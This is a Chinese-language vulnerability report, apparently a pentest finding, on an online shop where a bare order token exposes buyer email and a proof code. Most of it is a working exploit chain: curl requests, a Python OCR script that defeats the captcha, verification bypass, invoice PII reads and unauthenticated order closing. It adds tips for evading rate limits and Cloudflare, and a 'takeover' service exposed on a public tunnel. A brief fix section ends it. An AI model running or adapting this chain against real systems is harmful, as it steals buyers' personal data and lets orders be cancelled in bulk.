# 订单 token 单凭据链：proof_code 泄露 → lookup_pass → verify → 发票 PII / 关单

## 一句话
订单结果页 URL `/shop/orders/{token}` 的 32 位 base62 token 是 `/status`、`/invoice`、`/close`、`/pay` 的唯一凭据，不校验 Cookie/shop_holder/lookup_pass。拿到 token 即可零鉴权读出买家邮箱和明文购买凭证 `proof_code`，再用 `proof_code` 通过 `/shop/orders/verify` 拿到 30 分钟 verified，读发票 PII、执行 replace/close。

## 前置条件
- 一个订单 token（32 位 base62，路径段 `/shop/orders/{token}`）。来源：订单结果页被分享给客服/朋友、浏览器历史、Referer、反向代理/CDN 访问日志、聊天记录。
- 订单无需已付款，pending 即可；`/close` 对 pending 单直接生效。
- `/warranty/captcha` 的算术题是程序化可解的 SVG，无需人工。
- 无需账号、Cookie、受害者配合。

## 完整复现步骤

### 0. 自建靶单（只为复现，非必需）
```bash
BASE=https://<HOST>
curl -s "$BASE/shop/cars?code="                     # 找一个 status=free / selectable=true 的 team_id+seat_kind
curl -s -X POST "$BASE/shop/locks" -H 'Content-Type: application/json' \
  -d '{"team_id":5,"seat_kind":"short","email":"<TEST_EMAIL>"}'
curl -s -X POST "$BASE/shop/orders" -H 'Content-Type: application/json' \
  -d '{"team_id":5,"seat_kind":"short","email":"<TEST_EMAIL>","months":1,"code":"","expected_amount":"4.33","tax_included":false,"invoice":null}'
# → {"success":true,"order_url":"/shop/orders/<TOKEN>","out_trade_no":"T..."}
```

### 1. 零鉴权读买家邮箱 + 明文 proof_code
```bash
curl -sk "$BASE/shop/orders/<TOKEN>/status"
# 200 {"success":true,"order":{"stage":"pending","email":"buyer@example.com",
#      "amount":"8.67","can_pay":true,"proof_code":"CNAAN9"}}
```

### 2. 零鉴权拿数字 order_id
```bash
curl -sk "$BASE/shop/orders/<TOKEN>/invoice"
# 200 {"success":true,"order_id":76,"order_email":"buyer@example.com",
#      "amount":"8.67","paid":false}
```

### 3. 自动解算术验证码，为订单邮箱签 lookup_pass
`GET /warranty/captcha` 返回 base64/SVG 算术题（形如 `8x7`、`6x3`、`8+4`）与 `captcha_token`。渲染成 PNG 后 OCR：
```python
import base64, io, json, re, requests
import cairosvg, ddddocr
from PIL import Image

BASE = "https://<HOST>"
S = requests.Session()
S.headers["User-Agent"] = "<BROWSER_UA>"

c = S.get(f"{BASE}/warranty/captcha", verify=False).json()
svg = base64.b64decode(c["image"].split(",")[-1]) if "image" in c else c["svg"].encode()
png = cairosvg.svg2png(bytestring=svg)
text = ddddocr.DdddOcr(show_ad=False).classification(Image.open(io.BytesIO(png)))
m = re.search(r"(\d+)\s*([x*+/\-])\s*(\d+)", text.replace(" ", ""))
a, op, b = int(m.group(1)), m.group(2), int(m.group(3))
ans = {"x": a*b, "*": a*b, "+": a+b, "-": a-b, "/": a//b}[op]

r = S.post(f"{BASE}/warranty/check", json={
    "email": "buyer@example.com",              # /status 泄露的邮箱
    "captcha_token": c["token"],
    "captcha_answer": str(ans),
}, verify=False)
# 200 {"success":true,...} + Set-Cookie: session=eyJsb29rdXBfcGFzcyI6...（含 lookup_pass）
```
验证码识别不稳时：多取 3–5 题按 ddddocr 投票；tesseract(eng) 作为第二意见；答错会换题重试。

### 4. 用泄露的 proof_code 通过唯一凭证校验
```bash
curl -sk -X POST "$BASE/shop/orders/verify" -H 'Content-Type: application/json' \
  -H 'Cookie: session=<上一步的 session>' \
  -d '{"order_id":76,"proof":"CNAAN9"}'
# 200 {"success":true,"verified_until":1794679706,"method":"proof"}
# Set-Cookie: session=...verified_orders={"76":1794679706}...（30 分钟有效）
```

### 5. 读发票 PII
```bash
curl -sk "$BASE/shop/invoices/76" -H 'Cookie: session=<verified>'
# 200 {"success":true,"order_id":76,"order_email":"buyer@example.com","amount":"8.67",...}
```

### 6. 越过鉴权层后的业务动作（对照）
```bash
# 未 verify 基线：
curl -sk -X POST "$BASE/shop/orders/76/replace" -H 'Content-Type: application/json' \
  -H 'Cookie: session=<lookup_pass>' -d '{"team_id":9,"seat_kind":"short"}'
# 403 {"detail":"请先输入这笔订单的购买凭证"}

# verify 后同一请求：
curl -sk -X POST "$BASE/shop/orders/76/replace" -H 'Content-Type: application/json' \
  -H 'Cookie: session=<verified>' -d '{"team_id":14,"seat_kind":"short"}'
# 409 {"detail":"这笔订单没有在用的席位"}  ← 已进入业务逻辑，凭证门槛被绕过
```

### 7. 零 Cookie 关单（释放座位）
```bash
curl -sk -X POST "$BASE/shop/orders/<TOKEN>/close" -H 'Content-Type: application/json' -d '{}'
# 200 {"success":true,"message":"已取消","order":{"stage":"closed","can_pay":false,...}}
curl -sk "$BASE/shop/orders/<TOKEN>/status"
# 200 stage=closed, can_pay=false；重复 close → "已经取消过了"
```

### 8. 一键驻留封装
```bash
# 本机 127.0.0.1:8932，公网隧道 0.0.0.0:18794（X-Tunnel-Key 门禁）
curl -s 'http://127.0.0.1:8932/takeover?token=<TOKEN>&close=1'
curl -s 'http://<PUBLIC_IP>:18794/takeover?token=<TOKEN>&close=1' \
     -H 'X-Tunnel-Key: <TUNNEL_KEY>'
# → {"exposed":{...proof_code...},"verify":{"http":200},
#    "invoice_pii":{"http":200},"close_no_auth":{"http":200}}
# 无 key → 401
```
源码：`/opt/artex/data/sessions/conv-208/gpt_token_takeover_service.py`，审计落盘 `takeover_service_audit.jsonl`。

## 判据（缺一不算成立）
1. 零 Cookie `/status` 200 且明文回显 `email` + `proof_code`。
2. 零 Cookie `/invoice` 200 且回显数字 `order_id` + `order_email`。
3. `/warranty/check` 200 且 Set-Cookie 中出现 `lookup_pass`。
4. 未 verify 的 `/replace` 403「请先输入这笔订单的购买凭证」（证明凭证层存在）。
5. `verify` 200 + `verified_until` 未来时间；Cookie 含 `verified_orders`。
6. verified 后 `/shop/invoices/{id}` 200；`/replace` 不再是 403（变 409/200），即凭证层被越过。
7. 零 Cookie `/close` 200 且后续 `/status` 为 `closed`、`can_pay=false`。

## 常见失败原因
- token 非 32 位 base62 或已失效 → `/status` 404。
- `/invoice` 返回发票未申请：只是没有 invoice 记录，`order_id`/`order_email` 仍会回显。
- 验证码 OCR 错 → `/warranty/check` 400/换题；重取 3–5 题投票。
- 请求过快 → nginx 429「操作太频繁了」；间隔 1.2–2.5s，429 退避 35s。
- Cloudflare 拦空 UA → 固定浏览器 UA；平台 mitmproxy 下 curl 用 `-k`，requests 逐请求 `verify=False`（Session.verify 在该版本不生效）。
- `verify` 403：proof 错或 order_id 与 proof 不匹配；回 `/status` 重新取。
- `close` 对已付款单不生效；pending 单才可零鉴权关闭。

## 影响
任何拿到订单链接的人可：读买家邮箱/金额/购买凭证码；用 proof_code 取得该订单 30 分钟 verified，读发票 PII；执行 replace/close。零 Cookie close 可把 pending 单打成 closed 终态、作废支付链接、释放座位，配合 `/shop/locks` 可秒级抢锁，批量阻断正常交易。修复：`/status`、`/invoice`、`/close`、`/pay` 必须绑定下单会话或 proof/lookup_pass；订单 token 不能作为唯一凭据；敏感字段（proof_code、邮箱）在 token 级响应中脱敏；取消/替换需二次确认与归属校验。